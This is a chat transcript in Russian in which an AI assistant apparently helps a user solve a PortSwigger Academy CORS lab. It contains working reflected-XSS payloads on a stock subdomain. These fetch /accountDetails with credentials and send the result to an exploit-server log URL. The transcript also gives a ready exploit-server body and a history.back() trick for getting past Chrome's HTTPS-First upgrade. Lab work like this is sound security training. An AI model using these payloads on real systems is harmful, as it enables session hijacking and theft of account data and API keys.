GET /?productId=4&storeId=1%3Cscript%3Evar%20x%20=%20new%20XMLHttpRequest();x.onload%20=%20function%20()%20{%20location.replace(%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=%27%20+%20encodeURIComponent(x.responseText));%20};x.open(%27GET%27,%20%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,%20true);x.withCredentials%20=%20true;x.send();%3C/script%3E HTTP/1.1 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158" Sec-Ch-Ua-Mobile: ?0 Sec-Ch-Ua-Platform: "Windows" Sec-Fetch-Site: none Sec-Fetch-Mode: navigate Sec-Fetch-Dest: document Accept-Encoding: gzip, deflate, br Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Priority: u=0, i Connection: close
💡 Важные моменты
Проверка в Burp: В Repeater JavaScript не выполнится. Этот запрос нужен, чтобы убедиться, что сервер возвращает 200 OK и в HTML-ответе есть ваш скрипт без экранирования. Если ответ всё ещё 400 или скрипт экранирован (&lt;script&gt;), значит, storeId тоже проверяется, и нужно искать другой вектор.
Доставка эксплойта: Для сдачи лабораторной работы этот запрос — только для проверки. Сам эксплойт на exploit server должен перенаправлять жертву на stock.../?productId=4&storeId=1... с той же полезной нагрузкой в storeId.
Chrome 158: В свежих версиях Chrome (как у вас, Chrome/158) ужесточены правила для некоторых видов запросов, но для обычной навигации через document.location это не должно быть блокирующим фактором. Если storeId отражается, скрипт выполнится.
HTTP/2 200 OK Content-Type: text/html; charset=utf-8 X-Frame-Options: SAMEORIGIN Content-Length: 16 Stock level: 152
The user is testing XSS on storeId but got just "Stock level: 152" - no reflection. The storeId isn't reflected. Let me think about this lab.
This is "CORS vulnerability with trusted insecure protocols" - it's actually a CORS lab, not an XSS lab! The whole approach has been wrong. Let me reconsider.
In this lab, the app has a CORS vulnerability on the main site (trusts all subdomains including insecure ones). There's an XSS on the stock. subdomain via productId parameter (reflected). The exploit chains: XSS on stock subdomain → fetch accountDetails with credentials → exfiltrate.
Wait, but the productId returns 400 invalid product ID. Let me check - actually in this lab, the stock subdomain reflects productId in an "Invalid product ID" error message. Looking at the earlier response: <h4>ERROR</h4>Invalid product ID: 4<script>... - the payload WAS reflected! It's just that the response status is 400.
So the XSS IS there - the payload was reflected unescaped. The problem is the HTTP 400 status. But 400 status doesn't prevent HTML rendering - the browser will still render the body and execute scripts.
Wait, will it? Yes, browsers render error page bodies. Chrome renders 400 pages and executes scripts in them... actually, let me think. For error status codes, browsers do still parse and render the HTML body. Scripts execute.
Hmm, but there might be an issue with the X-Frame-Options or something. Actually no.
Wait - the key issue: the exploit needs to be delivered via the exploit server which does a redirect to the vulnerable stock subdomain. The XSS fires on the stock subdomain, does XHR to main site with credentials, exfiltrates.
So the previous 400 response actually showed the payload reflected! That's good. The user's original approach in the exploit server should work.
Now they're trying storeId, which doesn't reflect (returns "Stock level: 152"). So storeId is not the vector - productId is.
So the correct approach:
productId=4<script>...</script> - returns 400 but reflects the script
The exploit server body should redirect to stock subdomain with productId payload
The 400 status might be an issue... let me think
Actually, I recall now - in this specific lab, the productId parameter reflects the value in an error message. The HTTP status is 400 but the body contains the reflected payload. Browsers DO execute scripts on 400 error pages.
So the original exploit body should have worked. But it didn't based on logs (no /log?key= from victim).
Let me look at the earlier logs again - victim did GET /exploit/ but no /log?k= or /log?key= from victim.
Possible issues:
The exploit body script wasn't correct
The redirect to stock didn't happen
The XSS on stock didn't execute
The XHR to accountDetails failed (CORS?)
The exfil fetch failed
Wait - the lab is about CORS. The key point is that the main site's /accountDetails endpoint reflects Origin in ACAO with credentials. When XSS runs on stock subdomain (which is a trusted "insecure protocol" subdomain), the origin is http://stock... and the server responds with ACAO: http://stock... - so the XHR works.
But - Chrome blocks mixed content. The stock subdomain is HTTP, and the XSS does XHR to HTTPS main site. HTTP page loading HTTPS resource - that's fine (upgrade). But wait - the XSS is served on HTTP stock subdomain, so the page is HTTP. XHR from HTTP page to HTTPS endpoint - that's not mixed content (mixed content is HTTPS page loading HTTP resources). HTTPS is more secure, so that's fine.
But there's another issue: the exfil is to https://exploit-...exploit-server.net/log?k=. From HTTP page to HTTPS - fine.
Hmm, so what's blocking?
Actually wait - I recall now. In this lab, browsers have a specific protection. When the XSS is served over HTTP (on the stock subdomain), and it does XHR with withCredentials: true to an HTTPS endpoint... this might trigger mixed content blocking depending on browser version. Or the session cookie might be marked Secure and not sent over HTTP.
Actually the key: the session cookie for the target. If it's set with Secure flag, it won't be sent from an HTTP page's XHR... but actually XHR to HTTPS endpoint should send Secure cookies even if the page is HTTP, because the request itself is HTTPS. So that should be fine.
Let me reconsider. In newer Chrome, mixed content blocking might block the navigation from the exploit server (HTTPS) to stock subdomain (HTTP). Wait, the exploit server is HTTPS and it does document.location to HTTP stock subdomain - that's a downgrade navigation, which is allowed (it's navigation, not subresource).
Then on the HTTP stock page, XSS runs. It does XHR to HTTPS - that's an upgrade, allowed.
Hmm.
Actually let me think about this from a different angle. In the lab, maybe the issue is Chrome version. Chrome 158 is very new. Let me think what could be different.
Actually the more likely issue - looking at user's earlier attempts, they tried both ?k= and ?key= in the exfil URL, and got /log requests only from themselves. So the victim never triggered the exfil.
Possible issues with the exploit chain:
The XSS on stock subdomain didn't run
XHR failed
Exfil failed
Let me verify the XSS reflection. Earlier response: Invalid product ID: 4<script>var x = ...;x.send(); - the payload is reflected! But note - the closing </script> in that response was NOT there! Look: ...x.withCredentials = true;x.send(); - no closing tag!
Wait, that's because the user encoded it as %3C/script%3E which is </script> after URL decoding... but in the error response, they showed the reflected body. Let me re-read:
<h4>ERROR</h4>Invalid product ID: 4<script>var x = new XMLHttpRequest();x.onload = function () { location.replace('https://exploit-...log?k=' encodeURIComponent(x.responseText)); };x.open('GET', 'https://0a88.../accountDetails', true);x.withCredentials = true;x.send();</script>
Wait, there's a problem! Look at:
location.replace('https://...log?k=' encodeURIComponent(x.responseText));
There are spaces instead of + between the string and encodeURIComponent! The + was URL-encoded as %2B maybe? Or it got lost?
Oh I see - in the original request %20+%20 - the + in URL query is interpreted as space! So ...log?k=' + encodeURIComponent... became ...log?k=' encodeURIComponent... (spaces where + was). Actually wait, the request has %27%20+%20encodeURIComponent - the + here is a literal + in the URL, which becomes space when decoded? No - + in URL query string represents a space. So %27%20+%20 = ' + should have been ' + but the + might be interpreted as space, giving ' (space-space-space).
Hmm, that would break the JS. But actually in URL, + in query string IS a space when decoded. So the server sees ' encodeURIComponent with no plus operator - that's a syntax error!
Wait but the issue is the server is reflecting the decoded value. If the user sent %20+%20, server decodes + as space, giving three spaces. Then when reflected in the error HTML, it shows three spaces. Then in the browser, ' encodeURIComponent(...) - this is a syntax error because there's no operator between the string and the function call!
Actually, if there's no operator and no semicolon between '...' and encodeURIComponent(...), that's a syntax error in JS. But wait - 'string' encodeURIComponent(...) - yes, that's a syntax error.
Hmm but that error appeared in the REFLECTED response. But the user is now trying storeId which returns just "Stock level: 152" - no reflection.
OK let me refocus. The user's LAST test shows:
text
HTTP/2 200 OK Content-Length: 16 Stock level: 152
storeId doesn't reflect. So storeId is not the vector.
The productId DID reflect, just with a 400 status. And the 400 status is fine for XSS (browser executes scripts on error pages).
So the correct approach is productId. And we need to fix the payload:
Use %2B for + in URL, not + or %20+%20
Or use concat or template literals
Also, the closing </script> needs to be there for the inner script to close properly, but if we're already inside an HTML context where the server reflects it, then the reflected <script>...</script> will execute. The %3C/script%3E should decode to </script> on the server side... but the earlier response didn't show </script>!
Wait, looking again at the earlier response:
...x.withCredentials = true;x.send();</script>
Actually yes there IS a </script> at the end! Sorry, I missed it. OK so the reflection works, the script tags are there.
So the XSS is there on productId. But the status is 400. And browsers DO execute scripts on error pages.
The issue now is:
Getting the victim to visit the URL
The XSS to execute (400 status shouldn't block this)
The XHR to work (CORS)
Exfil to work
Let me think about the exploit server approach. The user puts a script on the exploit server that redirects to the vulnerable URL. That should work.
But wait - in the log we saw GET /exploit/ 200 from victim but no /log from victim. So the redirect happened but something after didn't.
Possible issue - Chrome blocks navigation from HTTPS exploit server to HTTP stock subdomain? Actually no, plain HTTP navigation is allowed (only framed content and subresources are blocked for mixed content).
Wait - the exploit server is on HTTPS. The script does document.location = 'http://stock...'. That's a top-level navigation from HTTPS to HTTP. Allowed in most browsers (with a warning maybe, but it happens).
Hmm. Let me think about CORS. The XHR from stock subdomain to main site's /accountDetails:
Origin: http://stock.0a88...
Request: GET https://0a88.../accountDetails
withCredentials: true
The server needs to respond with:
Access-Control-Allow-Origin: http://stock.0a88... (reflecting Origin)
Access-Control-Allow-Credentials: true
If the server only allows origins with HTTP (the "insecure protocol" vulnerability), then stock subdomain being HTTP is key. Good.
But wait - there's a mixed content issue I keep coming back to. The stock page is HTTP. It does XHR to HTTPS. This is not "mixed" in the blocking sense (HTTPS is secure). But there might be another Chrome protection...
Actually - I just recalled. Chrome 158 might have stricter CORS or SameSite cookie handling. The session cookie for the main site is probably marked SameSite=Lax. For a cross-site XHR from stock subdomain to main site... wait, stock is a subdomain of main, so it's same-site (same registrable domain).
OK so SameSite shouldn't block it.
Let me approach differently. What's the actual working solution for this lab?
The standard PortSwigger solution for "CORS vulnerability with trusted insecure protocols":
Notice the CORS allows any subdomain (including HTTP ones)
Find reflected XSS on stock subdomain via productId
Craft exploit: redirect to stock subdomain with XSS payload that fetches accountDetails and exfiltrates
The productId reflection is the key. The XSS payload should be the accountDetails exfil.
Let me look at the standard payload:
html
<script> document.location="http://stock.LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit-EXPLOIT-ID.exploit-server.net/log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://LAB-ID.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1" </script>
Notice: the </script> inside productId is %3C/script%3E. This is required because otherwise the HTML parser on the page would see the first </script> and close the OUTER script tag (the one in the exploit body). Wait no - the outer script is document.location="...". That's inside a <script> tag on the exploit server. If we write </script> anywhere in that string, the HTML parser will end the outer script tag early.
So yes, %3C/script%3E is needed.
But also - what about the + in the JS? In the string '...log?key=' + encodeURIComponent(...), the + is inside a JS string that's inside a URL query parameter. When the URL is parsed, + in the query string becomes a space! So the stock subdomain's error message would show ' encodeURIComponent without the plus - syntax error!
Solution: encode + as %2B, or use %20%2B%20, or restructure to avoid +. Or use template literals (but then backticks...). Or use .concat().
Actually, in the standard payload shown in the portswigger solution, let me check - they use + directly. But then in the URL, + is fine? No, + in URL query is space.
Wait let me test this mentally. URL: ?productId=4<script>...location = 'https://...log?key=' + encodeURIComponent(...)...</script>&storeId=1
When browser parses this URL and makes the HTTP request, it percent-encodes the query string. So < becomes %3C, > becomes %3E, space becomes %20, etc. But + stays as + in the request! Because + is not a special character for URL encoding - it's already URL-safe.
So the server receives ...log?key=' + encodeURIComponent... with the literal +.
Then when the server parses the query string, it decodes + to space. So the reflected value would be ' encodeURIComponent - without the plus!
Hmm, that would break JS. But the PortSwigger solution works...
Oh wait, I need to re-read. The productId parameter VALUE contains +. The server decodes + to space. So the reflected value has space where + was.
But the PortSwigger solution is known to work... So maybe the server doesn't decode + to space in this particular case? Or maybe the payload uses %2B?
Actually, let me look at the actual portswigger payload from memory:
text
<script> document.location="http://stock.LAB.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit.EXPLOIT.net/log?key=' + encodeURIComponent(this.responseText); }; req.open('GET', 'https://LAB.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); %3C/script%3E&storeId=1" </script>
Yes it uses +. And it works. So either:
The browser encodes + as %2B when navigating (unlikely - + is URL-safe)
The server doesn't decode + to space in this case
The solution uses %2B in practice
Hmm, let me look at the user's earlier Burp request again:
text
GET /?productId=4%3Cscript%3E...log?k=%27%20+%20encodeURIComponent...
They sent + (as %20+%20). The response showed ' encodeURIComponent (spaces). So the server DID decode + to space.
This means the payload must encode + as %2B for the JS to work. Or avoid +.
Let me look at the user's most recent reflection:
Invalid product ID: 4<script>var x = new XMLHttpRequest();x.onload = function () { location.replace('https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?k=' encodeURIComponent(x.responseText)); };...
Yes! Confirmed - ' encodeURIComponent (three spaces instead of +). This is a JS syntax error. The XSS script would fail to execute.
So the fix is: use %2B for the plus operator, or restructure.
Let me also note - the user is trying productId with <script> but getting 400. But the reflection happens in the 400 error page! The 400 response shows the payload. So the browser WILL render the 400 page and execute the script. Chrome does render scripts in error response bodies.
But wait - is it possible that Chrome blocks scripts in 400 responses? Let me think... No, I believe Chrome renders and executes scripts in HTML error responses. Status code doesn't affect script execution.
OK so the fix is:
Use productId (which reflects) - not storeId (which doesn't)
Fix the + encoding - use %2B or restructure to avoid +
Also, maybe there's an issue with the XHR. Let me check: from HTTP stock page, XHR to HTTPS main site - that should work.
Let me structure the fix. I'll provide:
Explanation of the storeId not reflecting
Explanation that productId DOES reflect but with 400 status
Explanation of the + bug
Fixed Burp request to verify
Fixed exploit server body
Actually, the user's current question is just showing the storeId response. Let me address:
storeId doesn't reflect → correct, use productId
The productId reflection works (even with 400 status)
But the + in the payload gets decoded as space, breaking the JS
Fix: encode + as %2B
Wait, but I should also verify this is really the issue. Let me think again about whether Chrome executes scripts in 400 responses.
Actually I want to double-check. Chrome absolutely does execute scripts in error responses. The 400 page is still HTML and gets parsed and rendered. Many XSS attacks rely on this.
So the fix:
Use productId
Fix + → %2B
Also verify the XHR is correct
Let me also consider: maybe the issue is CORS after all. But since the lab is called "CORS vulnerability with trusted insecure protocols", it should work.
Actually, let me look once more at the reflection:
location.replace('https://exploit-...log?k=' encodeURIComponent(...))
This should have been:
location.replace('https://exploit-...log?k=' + encodeURIComponent(...))
The + should be there. It's missing. So JS syntax error. The whole script fails to parse. XSS doesn't execute. No exfil. That matches the logs (no /log from victim).
So the fix is to use %2B instead of + in the URL.
Let me write the correct exploit server body:
html
<script> document.location="http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/?productId=4%3Cscript%3Evar req = new XMLHttpRequest(); req.onload = function() { location = 'https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=%27%2BencodeURIComponent(this.responseText); }; req.open('GET', 'https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send();%3C/script%3E&storeId=1" </script>
Wait, but the whole thing is inside document.location="...". The quotes inside would terminate the string early. Need to be careful with quoting.
Let me use single quotes inside:
html
<script> document.location='http://stock.../?productId=4%3Cscript%3Evar req = new XMLHttpRequest(); req.onload = function() { location = "https://exploit.../log?key=" %2B encodeURIComponent(this.responseText); }; req.open("GET", "https://.../accountDetails", true); req.withCredentials = true; req.send();%3C/script%3E&storeId=1'; </script>
Hmm, this is getting complicated with quotes. Let me think about what the URL-decoded payload should look like when reflected in the stock page HTML:
html
<script>var req = new XMLHttpRequest(); req.onload = function() { location = "https://exploit.../log?key=" + encodeURIComponent(this.responseText); }; req.open("GET", "https://.../accountDetails", true); req.withCredentials = true; req.send();</script>
This needs to run as JS. That works.
Now, the URL that sends this payload:
productId=4<script>var req = new XMLHttpRequest(); req.onload = function() { location = "https://exploit.../log?key=" %2B encodeURIComponent(this.responseText); }; req.open("GET", "https://.../accountDetails", true); req.withCredentials = true; req.send();</script>
&storeId=1
Then this URL is used in document.location='...'. But the URL itself is inside a string in the outer script. Double quotes inside the outer script would break the outer string. So the inner payload should use single quotes for JS strings, or the outer should use single quotes and inner double.
Best: outer uses single quotes, inner uses double quotes:
html
<script> document.location='http://stock.../?productId=4%3Cscript%3Evar req = new XMLHttpRequest(); req.onload = function() { location = "https://exploit.../log?key=" %2B encodeURIComponent(this.responseText); }; req.open("GET", "https://.../accountDetails", true); req.withCredentials = true; req.send();%3C/script%3E&storeId=1'; </script>
But wait - the outer script has single quotes around the URL. The inner payload has double quotes. But the outer script tag has no closing issue because %3C/script%3E is the encoded version.
Also, one more thing: I mentioned %2B for the plus. But actually in the JS string, + is a JS operator. In the URL, when the browser sends it, + in the query string gets sent as +. When the server parses the query string, + becomes space. So the reflected value has space instead of +, breaking JS.
So yes, we need %2B in the URL. When the server decodes %2B it becomes +. The reflected HTML will have + as operator.
Wait, but there's a subtlety: the URL from the exploit server. The exploit server script does document.location='http://stock.../?productId=...%2B...'. When the browser navigates, it sends the URL as-is (mostly). Does the browser decode %2B before sending? No, it sends %2B encoded. The server decodes it to +. Good.
But if the browser is sending the URL from document.location, it might re-encode %2B as %252B? No, %2B is already encoded - browser should send it as-is. Well, actually browsers might decode then re-encode, but + in query gets encoded as + not %2B... this is getting tricky.
Actually, when the browser navigates to a URL, it doesn't decode percent-encodings in the URL before sending. So %2B stays as %2B in the request. Server decodes to +. Good.
But when the server reflects the value in HTML - does it HTML-encode? If productId is reflected in HTML as 4<script>..., the < and > are not HTML-encoded (that's the vulnerability). So the + from %2B decoding is also not encoded. Good.
OK so the fix is:
Use productId (not storeId)
Encode + as %2B in the URL payload
Use proper quoting
Let me also address the user's immediate concern: the storeId returns "Stock level: 152" with no reflection. So storeId is not the vector. Go back to productId.
Now let me write the response. The user showed the storeId result. I should explain:
Correct - storeId doesn't reflect, so it's not the vector
Go back to productId - it DOES reflect (I saw it in their earlier response)
But the 400 status doesn't matter for XSS execution
However, the + in their payload gets decoded as space, breaking JS
Fix: use %2B for the plus
Let me write the Burp request to verify:
text
GET /?productId=4%3Cscript%3Ealert(document.domain)%3C/script%3E&storeId=1
Simple test - if alert fires, XSS works. But in Burp, JS won't execute. Need to use browser.
For the working exploit:
productId=4%3Cscript%3E...(payload)...%3C/script%3E
Use %2B for + in the JS
Let me draft the Burp request for verification (to see the reflection is clean):
text
GET /?productId=4%3Cscript%3Ealert(1)%3C/script%3E&storeId=1
Then to verify the full payload reflects cleanly:
text
GET /?productId=4%3Cscript%3Evar%20req%20=%20new%20XMLHttpRequest();req.onload%20=%20function()%7Blocation=%27https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=%27%2BencodeURIComponent(this.responseText);%7D;req.open(%27GET%27,%27https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%27,true);req.withCredentials=true;req.send();%3C/script%3E&storeId=1
And the exploit server body:
html
<script> document.location='http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/?productId=4%3Cscript%3Evar req = new XMLHttpRequest();req.onload = function(){location="https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key="%2BencodeURIComponent(this.responseText);};req.open("GET","https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails",true);req.withCredentials=true;req.send();%3C/script%3E&storeId=1'; </script>
Hmm, but the outer script has single quotes and inside has double quotes - good. But wait, location="..." - that uses double quotes inside single-quoted string - OK.
But the string 'GET' - those are inside the URL inside single-quoted string! That would break:
'...?productId=4<script>...req.open("GET",...)...</script>&storeId=1'
Wait, I used double quotes for "GET" inside. Good. Let me re-check:
Outer: document.location='...'
Inside the string, the JS payload uses double quotes: "GET", "https://...", "https://...log?key="
No single quotes inside → no break. Good.
But the location = "..." - the local variable is location, assigning to it navigates. That's fine.
Actually, location="https://..." - assigning a string to location. Browser navigates. Fine.
Hmm, but I should double check - the payload uses location="..." which navigates the current page (stock subdomain) to the exploit log URL. But the exfil should just be a fetch/XHR or image beacon, not a navigation. Because if it navigates away, that's fine for exfil but loses the page. Actually navigation works for exfil too - the browser requests the exfil URL with the data.
Wait, but the data might be too long for a GET URL. The accountDetails response could be large. Let me check - in this lab, accountDetails returns something like:
json
{ "username": "administrator", "email": "...", "apikey": "...", ... }
The apikey is what we need. Small enough. Navigation with GET should work.
OK let me finalize the response.
Also - about the 400 status. I should reassure the user that 400 responses still execute scripts in browsers. This is important because they might think 400 blocks XSS.
Actually let me reconsider whether Chrome executes scripts on 400 error pages. I'm fairly confident it does, but let me double check... Yes, browsers parse and render the HTML body of error responses. Scripts execute. Status code only matters for some things like form submission, caching, etc. XSS payloads in error pages are a known technique.
OK writing the response now.
One more consideration - maybe the actual issue with the exploit is that the 400 response has X-Frame-Options: SAMEORIGIN which would block framing, but that's not relevant here since we're not framing.
Also - the X-Content-Type-Options: nosniff header. If present, and Content-Type is text/html, scripts still execute. nosniff only matters when Content-Type is ambiguous.
The Content-Type was text/html; charset=utf-8. Scripts execute. Fine.
OK response time. I'll:
Explain storeId doesn't reflect - productId is the vector
400 status doesn't block XSS - the earlier reflection showed the payload in HTML
But the payload had a bug: + decoded as space, breaking JS
Fix: use %2B
Provide corrected Burp request to verify
Provide corrected exploit server body
Note about storeId=1 being harmless
Actually let me also think - maybe I should simplify and recommend testing with a simple payload first:
text
productId=4%3Cscript%3Ealert(1)%3C/script%3E
If alert fires (in browser), then the reflection works. Then use the full payload.
Let me write this concisely in Russian.
Всё верно — storeId не отражается, сервер просто возвращает «Stock level: 152». Значит, вектор — обратно productId. И да, в вашем предыдущем ответе productId уже отражался в HTML как <script>...</script> — просто со статусом 400. Это ключевой момент.
Почему 400 не мешает XSS
Браузеры парсят и рендерят HTML в телах ответов с ошибочными статусами. 400 Bad Request не запрещает выполнение скриптов в теле — это не 204 и не Content-Type: text/plain. Именно поэтому в вашем предыдущем ответе payload был в HTML без экранирования: <h4>ERROR</h4>Invalid product ID: 4<script>...</script>. Скрипт там должен выполниться.
Что реально сломало эксплойт
В вашем отражённом payload видна вот эта строка:
text
location.replace('https://...log?k=' encodeURIComponent(x.responseText))
Между строкой и encodeURIComponent — пробелы вместо +. Это синтаксическая ошибка JS, скрипт не выполнится, location.replace не произойдёт, эксфильтрации нет. Совпадает с логами: жертва ходит на /exploit/, но ни одного /log?key= от неё нет.
Причина: вы отправили %20+%20. Сервер декодировал + в query-string в пробел. Нужно кодировать сам + как %2B.
Проверка в Burp Repeater
Сначала минимальный тест — убедиться, что alert’ится (открывать URL в браузере, не в Repeater):
text
GET /?productId=4%3Cscript%3Ealert(document.domain)%3C/script%3E&storeId=1 HTTP/1.1 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8 Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Connection: close
Если alert вылетает — отражение рабочее, дело было только в +.
Рабочий payload для проверки отражения
text
GET /?productId=4%3Cscript%3Evar%20req=new%20XMLHttpRequest();req.onload=function()%7Blocation=%22https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key=%22%2BencodeURIComponent(this.responseText);%7D;req.open(%22GET%22,%22https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails%22,true);req.withCredentials=true;req.send();%3C/script%3E&storeId=1 HTTP/1.1 Host: stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net Cookie: session=MZtEheIUgElG3J8zWLzCzy9mCLSvi2AW Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8 Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7 Connection: close
В отражённом HTML теперь должно быть ...key=" + encodeURIComponent(...) — с оператором +, а не с пробелами.
Рабочее тело для exploit server
В Body на exploit server:
html
<script> document.location='http://stock.0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/?productId=4%3Cscript%3Evar req = new XMLHttpRequest();req.onload = function(){location="https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key="%2BencodeURIComponent(this.responseText);};req.open("GET","https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails",true);req.withCredentials=true;req.send();%3C/script%3E&storeId=1'; </script>
Ключевые правки против предыдущей версии:
Было
Стало
Почему
storeId как вектор
productId
storeId не отражается (ваш последний ответ это подтвердил)
+ в query
%2B
+ декодируется сервером в пробел → синтаксическая ошибка JS
</script> сырой
%3C/script%3E
иначе внешний <script> на exploit server закроется раньше времени
'...' внутри JS
"..." внутри JS
чтобы не порвать одинарные кавычки внешнего document.location='...'
Дальше — Store → Deliver to victim. В логе должен появиться GET /log?key=... с IP жертвы (10.0.3.184). Пока в логах есть только ваши собственные GET /log с 144.31.17.192 — эксфильтрации от жертвы не было ни разу.
HTTP/2 400 Bad Request Content-Type: text/html; charset=utf-8 X-Frame-Options: SAMEORIGIN Content-Length: 74 <h4>ERROR</h4>Invalid product ID: 4<script>alert(document.domain)</script>HTTP/2 400 Bad Request Content-Type: text/html; charset=utf-8 X-Frame-Options: SAMEORIGIN Content-Length: 371 <h4>ERROR</h4>Invalid product ID: 4<script>var req=new XMLHttpRequest();req.onload=function(){location="https://exploit-0a4900290341b85381e33372011100dc.exploit-server.net/log?key="+encodeURIComponent(this.responseText);};req.open("GET","https://0a8800c1038eb8da810a34e2001500cc.web-security-academy.net/accountDetails",true);req.withCredentials=true;req.send();</script>
Пользователь показывает, что простой XSS-payload 4<script>alert(document.domain)</script> отражается в ответе 400, но, вероятно, не выполняется в браузере. Он хочет понять, почему, и как это обойти. Мне нужно найти информацию о лабораторной работе PortSwigger "CORS vulnerability with trusted insecure protocols". Поищу.
Найдено 20 веб-страниц
Откроем некоторые результаты.
Просмотр 4 страниц
[CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough/README.md at main · AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough](https://github.com/AdityaBhatt3010/CORS-vulnerability-with-trusted-insecure-protocols-BurpSuite-Walkthrough/blob/main/README.md#1)
[Write-up: CORS vulnerability with trusted insecure protocols @ PortSwigger Academy](https://raw.githubusercontent.com/frank-leitner/portswigger-websecurity-academy/refs/heads/main/13_cross_origin_resource_sharing_CORS/CORS_vulnerability_with_trusted_insecure_protocols/README.md#1)
[Solving “CORS vulnerability with trusted insecure protocols” (PortSwigger) — and Getting Around…](https://medium.com/@emirsozeres/solving-cors-vulnerability-with-trusted-insecure-protocols-portswigger-and-getting-around-41d98b0d1d07)
[PortSwigger Walkthrough - CORS vulnerability with trusted insecure protocols](https://ch3ngo.github.io/posts/cors-trusted-insecure-protocols/)
В результатах поиска есть важная информация. В частности, результат 5 (Medium) объясняет, что в Chrome 158 включен режим HTTPS-First, который автоматически обновляет http://stock... до https://..., что приводит к ошибке сертификата, и XSS не срабатывает. Также упоминается обходной путь с использованием истории переходов (back/forward). Результат 6 (ch3ngo.github.io) показывает рабочий эксплойт, использующий document.location на http://stock... с payload. Результат 4 (frank-leitner) также подтверждает, что XSS есть в productId, и что закрывающий тег </script> нужно кодировать.
Пользователь спрашивает, почему alert(document.domain) не срабатывает, хотя отражается. Скорее всего, причина в HTTPS-First в Chrome. Нужно объяснить это и предложить обходной путь. Также нужно отметить, что Burp Repeater не выполняет JavaScript, поэтому проверять нужно в браузере. Но пользователь, вероятно, проверял в браузере, и alert не появился. Причина — HTTPS-First.
Нужно дать ответ, основанный на этих источниках. Объяснить, что простой alert может не сработать из-за обновления до HTTPS, и предложить использовать document.location с payload, как в рабочих эксплойтах. Также можно упомянуть обходной путь с историей переходов.
Составлю ответ.
Ваш alert(document.domain) отражается в ответе, но не выполняется в браузере. Причина не в самом XSS, а в том, что Chrome 158 по умолчанию включает режим HTTPS-First (Always use secure connections). Он автоматически перенаправляет http://stock... на https://stock..., где сертификат не совпадает, и скрипт просто не успевает выполниться. В результате вы видите страницу с ошибкой сертификата, а не alert.
🛠️ Как это обойти и почему это важно для лабы
В этой лабораторной работе нужно не просто выполнить alert, а выполнить скрипт в контексте доверенного поддомена stock., чтобы затем украсть API-ключ через CORS. Простой alert не является целью — он лишь индикатор. Поэтому даже если бы он сработал, для решения лабы всё равно нужен полноценный эксплойт с XMLHttpRequest.
Решение: нужно заставить браузер жертвы загрузить http://stock... без автоматического апгрейда до HTTPS. В Chrome 158 для этого используется особенность истории переходов (back/forward):
Сначала жертва должна посетить вашу страницу на exploit-сервере (это происходит при доставке).
Затем скрипт на этой странице выполняет history.back() или history.go(-1), возвращаясь на предыдущую страницу в истории.
Если эта предыдущая страница отвечает 302 редиректом на http://stock..., Chrome не будет повторно применять HTTPS-апгрейд к URL, который ранее уже «провалил» апгрейд в этой вкладке. В результате http://stock... загрузится по обычному HTTP, и XSS выполнится.
💡 Рабочая структура эксплойта
Вместо прямого document.location = "http://stock..." используйте цепочку с редиректом. Вот как это может выглядеть:
Страница на exploit-сервере (Body): содержит скрипт, который инициирует навигацию.
Редирект: этот скрипт должен привести к URL, который отвечает 302 на http://stock.../?productId=....
Простейший способ — использовать сам exploit-сервер для создания редиректа. Например, можно создать страницу, которая сразу отдаёт 302 на нужный http://stock... URL. Затем основной скрипт делает history.back() или history.go(-1), чтобы вернуться на эту страницу-редирект.
